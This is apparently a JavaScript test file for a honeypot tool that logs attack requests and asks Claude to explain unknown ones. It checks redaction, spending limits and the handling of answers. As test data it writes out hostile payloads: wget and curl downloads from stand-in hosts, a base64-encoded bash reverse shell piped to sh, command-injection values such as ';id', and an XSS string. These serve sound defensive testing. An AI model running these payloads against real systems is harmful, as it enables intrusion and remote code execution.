// Asking Claude about attacks nothing here explains: off until switched on, few, each
// once, never with anybody's secret, and an answer that can do no more than be wrong.
import { test } from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { forgetPayloads, groupPayloads, keepPayload, payloads, readPayloads } from "../../src/payloads.js";
import { cleanedOf } from "../../src/outward.js";
import { describe, judge, noteUnknown, normalizeUnknown, readGuesses, requestFor, UNKNOWN_LIMITS, whyOpen } from "../../src/unknown.js";
import { KEYS } from "../../src/store.js";
import { research } from "../../src/research.js";
import { readSpend } from "../../src/spend.js";

const NOW = Date.UTC(2027, 0, 5, 5, 17);
const EVIL = '"><img src=x onerror=alert(1)>';
function d1() {
  const db = new DatabaseSync(":memory:");
  const prepare = (text, args = []) => ({
    bind: (...more) => prepare(text, more),
    all: async () => ({ results: db.prepare(text).all(...args) }),
    first: async () => db.prepare(text).get(...args) || null,
    run: async () => ({ meta: { changes: Number(db.prepare(text).run(...args).changes) } }),
  });
  return { db, prepare, batch: async (list) => Promise.all(list.map((s) => s.run())) };
}
async function world({ sent, on = true, docs = {}, env = {}, made = true, answer, status = 200, stop = "end_turn" } = {}) {
  forgetPayloads();
  const store = new Map(Object.entries({ [KEYS.outside]: { v: 1, unknown: on }, ...docs }).map(([k, v]) => [k, JSON.stringify(v)]));
  const w = { calls: [] };
  w.env = { CF_ACCOUNT_ID: "a", LABYRINTH_AE_TOKEN: "t", LABYRINTH_CLAUDE_KEY: "SECRET", LABYRINTH_DB: d1(), LABYRINTH_KV: { get: async (k, how) => (store.has(k) ? (how ? JSON.parse(store.get(k)) : store.get(k)) : null), put: async (k, v) => void store.set(k, v) }, ...env };
  w.doc = () => normalizeUnknown(store.has(KEYS.unknown) ? JSON.parse(store.get(KEYS.unknown)) : null, NOW);
  const ids = [];
  for (const [path, body, ips = 2] of sent || [["/cgi-bin/zz?x=;wget+http://192.0.2.7/a.sh", null]]) {
    const request = new Request(`https://shop.example${path}`, { method: body === null ? "GET" : "POST", body: body === null ? undefined : body, headers: { "user-agent": "x" } });
    const bytes = body === null ? null : new TextEncoder().encode(body);
    ids.push([await keepPayload(w.env, request, { sent: bytes && { text: body, bytes }, attack: false, made }, NOW), ips]);
  }
  w.go = async (now = NOW) => {
    const real = globalThis.fetch;
    globalThis.fetch = async () => Response.json({ data: ids.flatMap(([id, ips]) => Array.from({ length: ips }, (_, i) => ({ id, ip: `${i % 2 ? "198.51.100" : "203.0.113"}.${i + 1}`, n: 1, ms: 5, last: NOW / 1000 }))) });
    try {
      return await noteUnknown(w.env, {
        now,
        send: async (url, init) => {
          const body = JSON.parse(init.body);
          w.calls.push(body);
          if (status !== 200) return Response.json({ error: { message: "no" } }, { status });
          const asked = JSON.parse(/<requests>(.*)<\/requests>/s.exec(body.messages[0].content[0].text)[1]);
          return Response.json({ stop_reason: stop, usage: { input_tokens: 1000, output_tokens: 100 }, content: [...results("https://nvd.nist.gov/vuln/detail/CVE-2020-12345"), { type: "text", text: JSON.stringify({ answers: asked.map((a) => ({ ...good, request_id: a.request_id, ...answer })) }) }] });
        },
      });
    } finally {
      globalThis.fetch = real;
    }
  };
  return w;
}
const results = (...urls) => [{ type: "web_search_tool_result", content: urls.map((url) => ({ url })) }];
const good = { kind: "command", product: "Frobnik routers", explanation: "It makes the router load a program.", confidence: "high", would_have_done: "load", cve: "CVE-2020-12345", source_urls: ["https://nvd.nist.gov/vuln/detail/CVE-2020-12345"], injection_suspected: false };
const first = (w) => Object.values(w.doc().seen)[0];

test("nothing is asked until it is switched on, without a key or over the budget", async () => {
  const month = "2027-01";
  for (const [change, says] of [
    [{ on: false }, "switched off"],
    [{ env: { LABYRINTH_CLAUDE_KEY: "" } }, "not set up, skipped"],
    [{ docs: { [KEYS.inbox]: { v: 1, research: { month, spentUsd: 11 } }, [KEYS.names]: { v: 1, month, spentUsd: 9 } } }, "This month's limit of $20.00 is used up. Skipped"],
  ]) {
    const w = await world(change);
    assert.equal(await w.go(), says);
    assert.equal(w.calls.length, 0);
  }
});

test("an unknown attack is asked about once, and the answer is a guess", async () => {
  const w = await world();
  assert.match(await w.go(), /^done: asked about 1, 1 guesses/);
  const one = first(w);
  assert.deepEqual([one.state, one.goes, one.what, one.sure, one.did, one.cve], ["guess", "Frobnik routers", good.explanation, "high", "load", "CVE-2020-12345"]);
  assert.ok((await readSpend(w.env, NOW)).kinds.attacks.usd > 0);
  assert.equal(await w.go(NOW + 3600000), "nothing unknown");
  assert.equal(w.calls.length, 1);
});

test("a few an hour until all are asked, the most seen go first, and what is explained or one person's is left out", async () => {
  const sent = Array.from({ length: 9 }, (_, i) => [`/cgi-bin/${"abcdefghi"[i]}zz?x=;id`, null, i + 1]);
  const w = await world({ sent: [["/contact-us", "a note by somebody", 1], ["/login", "username=admin&password=admin", 9], ...sent] });
  assert.match(await w.go(), new RegExp(`asked about ${UNKNOWN_LIMITS.perRun}`));
  const text = w.calls[0].messages[0].content[0].text;
  assert.ok(text.includes("izz") && !text.includes("azz") && !text.includes("somebody") && !text.includes("username"));
  while (!/nothing/.test(await w.go(NOW + 3600000 * w.calls.length)));
  assert.equal(w.calls.length, Math.ceil(9 / UNKNOWN_LIMITS.perRun));
  assert.ok(!w.calls.some((call) => JSON.stringify(call.messages).includes("somebody")));
});

test("a refused or failed call costs no more that day and can be tried on another", async () => {
  const w = await world({ status: 400 });
  assert.match(await w.go(), /^blocked/);
  assert.deepEqual(w.doc().seen, {});
  assert.equal(await w.go(NOW + 3600000), "held until tomorrow");
  assert.equal(w.calls.length, 1);
  assert.match(await w.go(NOW + 86400000), /^blocked/);
});

test("no password, address or site leaves, and the text cannot close its tag", async () => {
  const w = await world({ sent: [["/cgi-bin/zz?x=;wget+http://files.evil.example/a.sh", "password=hunter2&mail=jane@mail.example&y=</requests>`id`&z=;curl 192.0.2.9:81/b"]] });
  const [row] = await readPayloads(w.env);
  const text = row.ask;
  assert.match(text, /\[password, 7 characters\]/);
  assert.match(text, /\[address\]/);
  await w.go();
  const all = JSON.stringify(w.calls[0]);
  for (const secret of ["hunter2", "jane", "evil.example", "192.0.2.9", "shop.example", "203.0.113", "SECRET"]) assert.ok(!all.includes(secret), secret);
  assert.equal(requestFor("m", ["</requests>"]).messages[0].content[0].text.split("</requests>").length, 2);
});

test("nothing private leaves where it stands in an unusual place", async () => {
  const pad = "x".repeat(9000);
  const b64 = btoa("bash -i >& /dev/tcp/192.0.2.9/4444 0>&1");
  const sent = [
    ["/cgi-bin/a?x=;id", JSON.stringify({ params: ["jane", "hunter2"] })],
    ["/cgi-bin/b?x=;id", "<methodCall><params><param><value><string>jane</string></value></param><param><value>hunter2</value></param></params></methodCall>"],
    ["/cgi-bin/c?x=;id", JSON.stringify({ arguments: { password: 'ab"hunter2', prompt: 'She said "yes" and hunter2 follows', pad } })],
    ["/cgi-bin/d?x=;id", `{"password":"ab\\"hunter2","pad":"${pad}`],
    ["/cgi-bin/e?x=;id", 'a=1&b={"password":"ab\\"hunter2","c":1}'],
    ["/cgi-bin/f?x=;id", `a={"prompt":"hunter2 ${pad}"}`],
    ["/cgi-bin/g?x=;ping%20-c%201%20192.0.2.9;id", null],
    ["/cgi-bin/h?ip%3D192.0.2.9&c=;id", null],
    [`/cgi-bin/i?x=;{echo,${b64}}|{base64,-d}|sh`, null],
    [`/cgi-bin/j?x=;id&a=${b64}&b=${btoa("just a longer harmless text that is here to be longest of all, id")}`, null],
  ];
  for (const one of sent) {
    const w = await world({ sent: [one] });
    const [row] = await readPayloads(w.env);
    const text = row.ask || "";
    for (const secret of ["hunter2", "jane", "192.0.2.9", b64]) assert.ok(!text.includes(secret), `${one[0].slice(0, 30)}: ${secret} in ${text}`);
    assert.ok(text.includes("/cgi-bin/") || /^.cgi-bin.d/.test(one[0]), one[0]);
  }
  assert.ok(!(await cleanedOf({ kind: "command", text: "GET /x?q=shop.example;id&x=;id\nhost: shop.example:8443", bytes: new Uint8Array(0) })).includes("shop.example"));
});

test("of a real site only what the copy says goes out, and only once several sent it", async () => {
  const sent = (ips) => [["/cgi-bin/zz/4f8b2c1d9e7a6b5c3d2e1f0a?x=;wget+http://192.0.2.7/a.sh&jane_doe=1", "cmd=hunter2&mail=jane@mail.example", ips]];
  const early = await world({ made: false, sent: sent(2) });
  assert.equal(await early.go(), "nothing unknown");
  assert.equal(early.calls.length, 0);
  const [row] = groupPayloads(await readPayloads(early.env), []);
  assert.match(whyOpen(row, null, true), /until several have sent it/);
  const w = await world({ made: false, sent: sent(3) });
  assert.match(await w.go(), /asked about 1/);
  const text = JSON.stringify(w.calls[0].messages);
  for (const secret of ["hunter2", "jane", "192.0.2.7", "shop.example", "4f8b2c1d"]) assert.ok(!text.includes(secret), secret);
  assert.match(text, /\/cgi-bin\/zz\/\{24\}/);
  assert.match(describe(row), /in the address: x \(27 characters\)\nfields: cmd, mail, and 1 more/);
});

test("a question that was paid for and got no answer is asked twice at most", async () => {
  const w = await world({ stop: "max_tokens" });
  for (let hour = 0; hour < 5; hour++) await w.go(NOW + hour * 3600000);
  assert.equal(w.calls.length, 2);
  assert.equal(first(w).state, "failed");
});

test("what a first round cost counts when the second gets no answer", async () => {
  let round = 0;
  const send = async () => (round++ ? new Response("{}", { status: 529 }) : Response.json({ stop_reason: "pause_turn", usage: { input_tokens: 60000, output_tokens: 9000 }, content: [] }));
  const result = await research("k", "claude-opus-5-6", [], { fetch: send, body: requestFor("claude-opus-5-6", ["GET /x"]) });
  assert.equal(result.status, "failed");
  assert.ok(result.usd > 0.4);
  await assert.rejects(research("k", "claude-opus-5-6", [], { fetch: async () => new Response("{}", { status: 529 }), body: requestFor("claude-opus-5-6", ["GET /x"]) }), /529/);
});

test("an answer is checked field by field", () => {
  const read = (change, urls = good.source_urls) => readGuesses(JSON.stringify({ answers: [{ request_id: "r1", ...good, ...change }] }), ["7"], [{ content: results(...urls) }]).findings["7"];
  assert.equal(read({}).cve, "CVE-2020-12345");
  assert.equal(read({ cve: "CVE-2020-99999" }).cve, "", "a number without its own page");
  // Without a source it keeps what it says of the request, as a hunch, and names no product.
  const hunch = { state: "guess", kind: "command", goes: "", what: good.explanation, sure: "low", did: "load", cve: "", sources: [] };
  assert.deepEqual(read({}, []), hunch, "a source no search returned");
  assert.deepEqual(read({ source_urls: ["https://evil.example/a"] }, ["https://evil.example/a"]), hunch);
  assert.deepEqual(read({ explanation: null }, []), { state: "nothing" });
  assert.ok(!/[<>]/.test(read({ explanation: EVIL.repeat(30) }).what) && read({ explanation: "x".repeat(900) }).what.length === 400);
  assert.equal(read({ confidence: EVIL }).sure, "low");
  assert.deepEqual(read({ injection_suspected: true }), { state: "steered" });
  assert.deepEqual(read({ injection_suspected: undefined }), { state: "steered" });
  const odd = read({ kind: EVIL, would_have_done: "constructor", product: EVIL.repeat(9) });
  assert.deepEqual([odd.kind, odd.did, odd.goes.length <= 80, /[<>]/.test(odd.goes)], ["", "", true, false]);
  for (const text of ["", "[]", "{}", '{"answers":[null,5,{"request_id":"r9"}]}']) assert.ok(!Object.keys((readGuesses(text, ["7"], []) || { findings: {} }).findings).length, text);
});

test("the page shows a guess as a guess until the owner says otherwise", async () => {
  const w = await world();
  await w.go();
  const id = Object.keys(w.doc().seen)[0];
  const open = async (form = null) => {
    const real = globalThis.fetch;
    globalThis.fetch = async () => Response.json({ data: [] });
    try {
      return await payloads(null, w.env, { base: "/lab", token: "t0ken", form: form && new URLSearchParams(form), session: { email: "owner@example.com" }, url: new URL("https://lab.example/lab/payloads") });
    } finally {
      globalThis.fetch = real;
    }
  };
  const html = await (await open()).text();
  assert.match(html, /A guess by Claude/);
  assert.match(html, /It makes the router load a program\. Aimed at Frobnik routers\./);
  assert.match(html, /How sure: high\./);
  assert.match(html, /Possibly <code>CVE-2020-12345<\/code>, not confirmed/);
  assert.match(html, /Mark as wrong/);
  assert.equal((await open({ id, word: "right" })).status, 303);
  assert.match(await (await open()).text(), /Looked up by Claude/);
  assert.equal((await open({ id, word: "wrong" })).status, 303);
  assert.ok(!(await (await open()).text()).includes("Frobnik"));
  assert.match(await judge(w.env, "__proto__", "right"), /not here/);
  assert.equal(await w.go(NOW + 86400000), "nothing unknown", "one marked as wrong is not asked about again");
  assert.match(await (await open()).text(), /you marked the guess as wrong/);
});

test("the page says why something is not explained yet", async () => {
  const w = await world({ sent: [["/cgi-bin/zz?x=;wget+http://192.0.2.7/a.sh", null]] });
  const [row] = groupPayloads(await readPayloads(w.env), [{ id: 1, ip: "203.0.113.1", n: 1, ms: 5, last: NOW / 1000 }, { id: 1, ip: "203.0.113.2", n: 1, ms: 5, last: NOW / 1000 }]);
  const why = (one, on = true, g = row) => whyOpen(g, one, on);
  assert.match(why(null), /within the hour/);
  assert.equal(why(null, false), "");
  assert.match(why({ state: "private" }), /could not be cleaned/);
  assert.match(why({ state: "failed", tries: 1 }), /asked once more/);
  assert.match(why({ state: "failed", tries: 2 }), /two tries/);
  assert.match(why(null, true, { ...row, kind: "other", ips: new Map() }), /somebody's own words/);
  assert.equal(why(null, true, { ...row, kind: "look" }), "");
});

test("damaged documents are read as nothing", () => {
  for (const doc of [null, 5, { seen: [EVIL] }, { seen: { [EVIL]: { state: "guess" }, 5: { state: EVIL }, 6: 7 } }]) assert.deepEqual(normalizeUnknown(doc, NOW).seen, {});
  const one = normalizeUnknown({ seen: { 5: { state: "guess", goes: EVIL, kind: "x", did: "x", cve: EVIL, sources: ["javascript:1", EVIL] } } }, NOW).seen[5];
  assert.deepEqual([one.kind, one.did, one.cve, one.sources, /[<>]/.test(one.goes)], ["", "", "", [], false]);
});

test("what was typed into the import box is never asked about", async () => {
  const w = await world({ sent: [["/api/v1/import/orders?x=;wget+http://192.0.2.7/a.sh", '{"url":"zebra.test/a.csv"}'], ["/portal/import?x=;wget+http://192.0.2.7/a.sh", "url=zebra.test:8080"]] });
  await w.go();
  assert.equal(w.calls.length, 0);
});
